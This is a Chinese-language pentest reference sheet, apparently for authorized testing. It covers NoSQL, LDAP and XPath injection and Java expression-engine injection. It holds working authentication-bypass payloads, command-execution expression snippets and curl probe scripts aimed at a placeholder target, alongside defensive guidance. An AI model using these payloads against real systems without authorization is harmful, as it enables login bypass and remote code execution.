---
id: nosql-ldap-xpath-and-el-injection
title: "NoSQL / LDAP / XPath 与表达式引擎注入：MongoDB 操作符、过滤器语法边界、SpEL/OGNL/EL/MVEL/JEXL 沙箱与三闸验证"
category: 01-Web
subcategory: nosql-expression-injection
granularity: matrix
summary: "MongoDB/Mongoose（$ne/$gt/$regex/$where、urlencoded vs JSON）操作符注入、LDAP 过滤器与 XPath 语法边界、SpEL/OGNL/JSP EL/MVEL/JEXL 表达式引擎沙箱限制与版本约束对照，附三闸最小无害验证片段。"
prerequisites:
  - "已获授权目标；先确认后端类型（Mongo/ES、LDAP/AD、XML/XPath、Java 表达式引擎版本）与注入入口"
  - "验证从无害算术/布尔差分开始，不在生产发命令执行/文件读取载荷；命令执行只在自建靶场"
  - "记录请求的 Content-Type（JSON vs application/x-www-form-urlencoded）与框架参数解析器差异"
reliability: medium
tags: [nosql, mongodb, mongoose, nosql-injection, ldap, ldap-injection, xpath, xpath-injection, spel, ognl, jsp-el, mvel, jexl, expression-language, ssti, sandbox, spring, struts2, three-gate]
sources:
  - "PayloadsAllTheThings/NoSQL Injection/README.md"
  - "PayloadsAllTheThings/LDAP Injection/README.md"
  - "PayloadsAllTheThings/XPATH Injection/README.md"
  - "PayloadsAllTheThings/Expression Language Injection/README.md"
  - "PayloadsAllTheThings/Server Side Template Injection/README.md"
  - "hack-skills/skills/nosql-injection/SKILL.md"
  - "hack-skills/skills/expression-language-injection/SKILL.md"
  - "hack-skills/skills/ssti-server-side-template-injection/SKILL.md"
  - "strix/strix/skills/vulnerabilities/query_language_injection.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

### 1. MongoDB / Mongoose 操作符注入判据

| 入口形态 | 典型 payload | 生效条件 | 判据 | 误报/边界 |
|---|---|---|---|---|
| JSON 登录体 | `{"username":{"$ne":null},"password":{"$ne":null}}` | 后端把 `req.body` 直接传入 `User.findOne({username, password})` 或 `findOne(req.body)` | 返回第一个匹配用户/登录成功 | 若先做 `typeof === 'string'` 或 schema 强类型校验，`$ne` 被拒/当字符串查询→不成立 |
| JSON 其他操作符 | `{"$gt":""}`、`{"$regex":"^a"}`、`{"$exists":true}`、`{"$in":["admin","root"]}`、`{"$or":[...]}` | 字段值被当作查询操作符对象 | 结果集异常（匹配多条/首条/长度变化） | `$where`/`$function` 在 MongoDB 4.4+ 默认禁用服务端 JS 或需 `allowDiskUse`，不保证可用 |
| URL 编码表单 | `username[$ne]=x&password[$ne]=x`、`user[$regex]=.*&pass[$gt]=` | 框架用 `qs`/PHP `[]` 解析成嵌套对象且未过滤 | 与 JSON 形态一致 | Express `extended:false`（querystring）不产生嵌套对象；PHP 需 `parse_str` 行为；WAF 可能拦 `[$` |
| 认证绕过变体 | `{"username":"admin","password":{"$ne":""}}`、`{"username":{"$regex":"^admin$"},"password":{"$ne":"x"}}` | 先按用户名查再比密码且密码用查询对象 | 账号被选中且不需正确口令 | 有的实现先 `findOne({username})` 再 `bcrypt.compare(输入, hash)`，输入是对象会抛错→500 而非成功 |
| Mongoose 特有 | `sanitizeFilter`（6.x+）过滤操作符；`strictQuery`；`castObject` 版本差异 | 关闭 `sanitizeFilter` 且未 `mongoose.trusted()` 才可能注入 | 同上 | Mongoose 6+ 对 `$where`/操作符默认行为变化，需看版本 |
| 聚合/正则 DoS | `$regex` 嵌套量词、`$function`/`$accumulator` JS | 聚合参数可控且服务端允许 JS | 高 CPU/超时，不是登录绕过 | 属可用性风险，不做压测；仅确认是否允许 JS 表达式 |
| Elasticsearch/其他 NoSQL | Lucene 查询语法 `*:*`、`_search?q=`、`script_fields`/Painless | 查询字符串直传 `q` 或脚本注入 | 返回全量/异常命中 | `script_fields` 常被禁用；ES 8 默认关闭部分脚本；按版本核实 |

### 2. LDAP 过滤器注入边界

| 项 | 说明 / 判据 |
|---|---|
| 过滤器语法 | `(&(objectClass=person)(uid=<input>)(userPassword=<pass>))`；`*` 通配、`(` `)` 逻辑分组、`\` 转义（RFC 4515：`\28` `\29` `\2a` `\5c` `\00`） |
| 经典绕过 | 用户名填 `*`（`uid=*` 匹配任意）、`*)(uid=*))(|(uid=*`、`admin)(\|(userPassword=*))`（闭合括号改变逻辑）；口令填 `*` 或空密码配合匿名/空绑定 |
| 盲注布尔差分 | `admin)(\|(description=*))` 返回 vs 过滤掉；用属性存在性 `(|(attr=*))` 判断 |
| 转义缺失判据 | 输入中的 `* ( ) \ NUL` 未按 RFC 4515 转义直接拼过滤器；观察列出用户/登入成功/错误差异 |
| 搜索型注入 | 用户搜索接口 `(&(cn=*<q>*)(objectClass=person))`，`q=)(|(cn=*)` 扩大范围 |
| 与其他 LDAP 概念区分 | JNDI/LDAP 远程类加载（Log4Shell）是 Java 命名服务，与过滤器注入不同；LDAP 匿名 bind 是配置问题 |
| 边界 | 只读目录/受保护属性不可读时，注入只能布尔盲注；AD 强制签名/通道绑定不影响过滤器注入本身；需确认后端真为 LDAP（登录失败文案/用户名枚举行为可作线索） |

### 3. XPath 注入边界

| 入口形态 | 典型 payload | 判据 |
|---|---|---|
| 字符串拼接查询 | 用户 `' or '1'='1`、`admin' or '1'='1`；口令 `x' or '1'='1` | 登录成功/返回全部节点 |
| 逻辑闭合 | `' or 1=1 or ''='`、`' or count(//user)>0 or '` | XPath 1.0 数字/布尔转换；`1=1` 为真 |
| 盲注函数 | `substring(//user[1]/password,1,1)='a'`、`string-length(...)`、`count(...)` | 响应/时间差差异；XPath 1.0 无 `sleep`，需用 `substring`/`count` 布尔盲注或实体扩展/正则（XPath 2.0） |
| 节点遍历 | `//user[position()=1]`、`//@*`、`//text()` | 返回隐藏节点/属性 |
| 边界 | 使用参数化 XPath（`XPathExpression` 变量绑定 `setVariable`/预编译）就不成立；只在前端做 XPath（浏览器 DOM 查询）不涉及服务端；XPath 2.0/3.0 函数更多但沙箱禁外部函数 |

### 4. 表达式引擎沙箱与版本约束矩阵

| 引擎 / 场景 | 语法入口 | 危险能力（仅自建靶场验证） | 沙箱/版本约束 | 无害三闸 |
|---|---|---|---|---|
| SpEL（Spring） | `#{...}`（模板/注解/`@Value`）、`${...}`（占位符，需配合求值） | `T(java.lang.Runtime).getRuntime().exec(...)`、`T(java.lang.ProcessBuilder)`、`T(java.nio.file.Files).readString(...)` | `SimpleEvaluationContext`（限制类型/属性/方法）比 `StandardEvaluationContext` 安全；`SpelParserConfiguration` 可禁类加载；Spring Cloud Gateway 写路由触发见 CVE-2025-41243 | `#{7*7}` → 49；`#{''.length()}` → 0；`#{T(java.lang.System).getProperty('java.version')}` 只读 |
| OGNL（Struts2） | `%{...}`、`${...}`（旧版）、`#{}` | `@java.lang.Runtime@getRuntime()`、`new java.lang.ProcessBuilder(...)`、`#context[...]`、`#_memberAccess` 改写 | Struts2 有 `excludedClasses`/`excludedPackageNames`/`allowStaticMethodAccess`/`allowPrivateAccess`；不同 S2 版本/S2-xxx 过滤差异大；CVE-2023-22527 是 Confluence 的 Velocity/OGNL 组合 | `%{7*7}` → 49；`%{#session}` 读上下文属性；`@java.lang.Math@max(1,2)` 静态只读 |
| JSP EL / JSF EL | `${...}`、`#{...}` | 隐式对象 `pageContext`/`applicationScope`/`sessionScope`；`''.getClass().forName(...)`、`request.getServletContext()`；EL 3.0 lambda | 容器 EL 实现（Tomcat `javax.el`/Jakarta EL）；`ELProcessor` 可定义函数/导入类；JSP 2.x 与 EL 3.0 能力不同 | `${7*7}` → 49；`${pageContext.request.method}`；仅输出上下文，不调用命令 |
| MVEL | `Runtime.getRuntime().exec(...)`、`@class`、`new java.io.File(...)` | 类似 SpEL 的反射/静态调用 | MVEL 本身无安全沙箱；仅靠白名单/`ParserContext` 限制；版本差异小 | `@java.lang.Math@max(1,2)` 或 `1+1` → 2 |
| JEXL（Apache Commons JEXL） | `${...}`（JEXL 语法，不是 JSP EL） | `new('java.lang.ProcessBuilder', ...)`、`''.class.forName(...)`、`new java.io.File(...)` | JEXL 3.x 的 `Sandbox`/`RestrictedPermissions`/`JexlPermissions.RESTRICTED` 可限制；JEXL 2.x 默认权限宽 | `${7*7}` → 49；`${'abc'.length()}` → 3 |
| FreeMarker / Velocity / Thymeleaf（补充） | FreeMarker `?new()`、`<#assign ex="freemarker.template.utility.Execute"?new()>`；Velocity `$class.inspect`；Thymeleaf `__${...}__` | 任意类实例化/反射 | FreeMarker 2.3.17+ 有 `TemplateClassResolver`（默认限制 `ObjectConstructor` 等）；Thymeleaf 3.1+ 限制 `T()`；版本约束强 | `${7*7}`/`[[${7*7}]]` → 49；模板只回显 |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- **NoSQL 注入的本质是"用户输入变成了查询结构"**：把 `req.body`/`req.query` 直接当查询条件传给 MongoDB/Mongoose 时，对象值里的 `$ne`/`$gt`/`$regex` 会被当成操作符；框架层把 `username[$ne]=x` 解析成嵌套对象。防护是入口对字段做类型断言（只允许 string/number）、使用白名单字段与 Mongoose `sanitizeFilter`/显式 `eq()`，而不是把请求体整体透传。JSON 与 urlencoded 两种形态都要测，因为解析器与 WAF 覆盖不同。
- **MongoDB 服务端 JS 不是万能**：`$where`、`$function`、`$accumulator` 属服务端 JS，MongoDB 4.4+ 对部分场景限制/禁用；即使不可用，`$regex`/`$gt` 仍可做认证绕过与盲注。判断时看返回结果/登录态，不只看是否 500；把 `$ne` 当字符串处理或 schema 校验会使其失效。
- **LDAP / XPath 都是"过滤器/查询字符串拼接"**：LDAP 的元字符是 `* ( ) \ NUL`，XPath 是 `' " ( ) [ ]` 与逻辑运算符。LDAP 需按 RFC 4515 转义，XPath 必须用变量绑定/参数化表达式；否则单引号闭合后 `or '1'='1`（XPath）或 `*)(\|(uid=*))`（LDAP）即可改变逻辑。LDAP 的 `*` 通配在用户名/口令任一字段都可能命中；匿名/空绑定是另一类配置缺陷。
- **表达式引擎的危险来自"能反射/实例化任意类"**：SpEL 的 `T(...)`、OGNL 的 `@class@method`、JEXL 的 `new()`/`.class`、MVEL 的 `Runtime` 都是拿到类加载器的路径。沙箱是否有效取决于上下文类型与版本：`SimpleEvaluationContext`（只读属性/白名单方法）与 JEXL `RestrictedPermissions`、FreeMarker `TemplateClassResolver`、Thymeleaf 3.1 限制、Struts 的 `excludedClasses/excludedPackageNames` 会显著改变结论；旧版/错误配置（如 `StandardEvaluationContext`、`allowStaticMethodAccess=true`）则高风险。
- **表达式入口常与模板注入重叠**：`#{...}`/`${...}`/`%{...}` 出现在参数、模板、错误消息、路由、请求头或网关过滤器配置中；先确认哪个值被真正交给引擎求值（回显 `7*7` 是否变成 49），再决定是否继续。某些 `${...}` 只是框架占位符（如 Spring `${db.url}`）而非 SpEL 求值，回显不变就是误报。
- **验证三闸**：① 算术/字符串回显（`7*7`→49、`'a'.length()`→1）证明求值；② 只读上下文/类信息（`System.getProperty('java.version')`、`pageContext.request`）证明能力；③ 命令/文件读取只在自建靶场验证。生产上停在第二闸，并给出引擎/版本/上下文证据。

## 可直接改参的检测 / 复核命令与结构片段（可立即复用的无害检测命令、请求骨架或分析片段）

### N1. NoSQL 登录绕过与布尔差分（自建测试账号/靶场）

```bash
TARGET="https://target.example.com"
# JSON 形态：先正常登录作为基线，再试操作符（仅对自建靶场/测试账号）
curl -sS -m 10 -X POST "$TARGET/api/login" -H 'Content-Type: application/json' -d '{"username":"probe_user","password":"wrong"}' -o /tmp/n0.json -w 'baseline=%{http_code}\n'
curl -sS -m 10 -X POST "$TARGET/api/login" -H 'Content-Type: application/json' -d '{"username":{"$ne":null},"password":{"$ne":null}}' -o /tmp/n1.json -w 'op_json=%{http_code}\n'
head -c 300 /tmp/n0.json; echo; head -c 300 /tmp/n1.json; echo
# urlencoded 形态（PHP/qs 嵌套解析）
curl -sS -m 10 -X POST "$TARGET/api/login" -H 'Content-Type: application/x-www-form-urlencoded' --data 'username[$ne]=x&password[$ne]=x' -o /tmp/n2.json -w 'op_form=%{http_code}\n'
head -c 300 /tmp/n2.json; echo
# 正则盲判：用户名匹配 admin 前缀，响应/耗时差异
curl -sS -m 10 -X POST "$TARGET/api/login" -H 'Content-Type: application/json' -d '{"username":{"$regex":"^admin"},"password":{"$ne":"x"}}' -o /tmp/n3.json -w 'regex=%{http_code} time=%{time_total}\n'
```

### L1. LDAP / XPath 探针（只读布尔差分）

```bash
TARGET="https://target.example.com"
# LDAP：正常不存在用户 vs 通配符，比较登录/搜索响应差异
curl -sS -m 10 -X POST "$TARGET/api/login" -H 'Content-Type: application/json' -d '{"username":"no_such_user_zz","password":"x"}' -o /tmp/l0.txt -w 'ldap_base=%{http_code} %{size_download}\n'
curl -sS -m 10 -X POST "$TARGET/api/login" -H 'Content-Type: application/json' -d '{"username":"*","password":"*"}' -o /tmp/l1.txt -w 'ldap_star=%{http_code} %{size_download}\n'
curl -sS -m 10 -X POST "$TARGET/api/login" -H 'Content-Type: application/json' -d '{"username":"admin)(|(uid=*))","password":"x"}' -o /tmp/l2.txt -w 'ldap_paren=%{http_code} %{size_download}\n'
# XPath：单引号闭合与恒真；用搜索接口（不登录）观察结果数量变化
curl -sS -m 10 "$TARGET/api/users?name=no_such_user_zz" | head -c 200; echo
curl -sS -m 10 "$TARGET/api/users?name='%20or%20'1'='1" | head -c 300; echo
```

### E1. 表达式引擎三闸探针（只读/回显）

```bash
TARGET="https://target.example.com"
# SpEL / Spring：寻找到会被求值的参数（如排序、模板、路由），先只发算术
curl -sS -m 10 -G "$TARGET/api/search" --data-urlencode "q=#{7*7}" -o /tmp/e1.txt -w 'spel=%{http_code}\n'; head -c 200 /tmp/e1.txt; echo
# OGNL / Struts2：%{7*7}（仅对明确是 Struts 的目标；现代版本已修补多数入口）
curl -sS -m 10 -G "$TARGET/api/search" --data-urlencode "q=%{7*7}" -o /tmp/e2.txt -w 'ognl=%{http_code}\n'; head -c 200 /tmp/e2.txt; echo
# JEXL：${7*7}
curl -sS -m 10 -G "$TARGET/api/search" --data-urlencode 'q=${7*7}' -o /tmp/e3.txt -w 'jexl=%{http_code}\n'; head -c 200 /tmp/e3.txt; echo
# 回显确认后再测只读上下文（示例：SpEL 取 java.version；按实际引擎改表达式）
curl -sS -m 10 -G "$TARGET/api/search" --data-urlencode "q=#{T(java.lang.System).getProperty('java.version')}" | head -c 200; echo
```

### G1. 本地三闸判定表

| 闸门 | 输入 → 期望 | 说明 | 未通过时 |
|---|---|---|---|
| Gate 1 求值 | `7*7` → 输出含 `49` | 证明字符串进入表达式引擎 | 回显原样→非表达式入口/被转义/占位符未求值 |
| Gate 2 只读能力 | `System.getProperty('java.version')` / `pageContext.request.method` → 输出真实值 | 证明反射/上下文访问成立 | 有 49 但无类访问→可能是受限上下文/沙箱 |
| Gate 3 影响（仅靶场） | 命令/文件读取只在本地隔离环境验证 | 生产不做 | 仅到 Gate 2 时写 `open_proof_gap` 或按信息泄露定级 |

### T1. 三态判定

| 状态 | 条件 |
|---|---|
| `confirmed` | NoSQL：操作符对象真实改变查询结果/登录成功；LDAP/XPath：元字符改变过滤器逻辑并导致越权结果；表达式：Gate 1+2 证明求值与类/上下文访问 |
| `ruled_out` | 输入被严格类型校验/参数化绑定/转义，响应与基线一致；`7*7` 原样回显；操作符被当字符串 |
| `open_proof_gap` | 只有错误文案差异/单次 500/只看到框架指纹，未证明查询逻辑或表达式求值改变 |
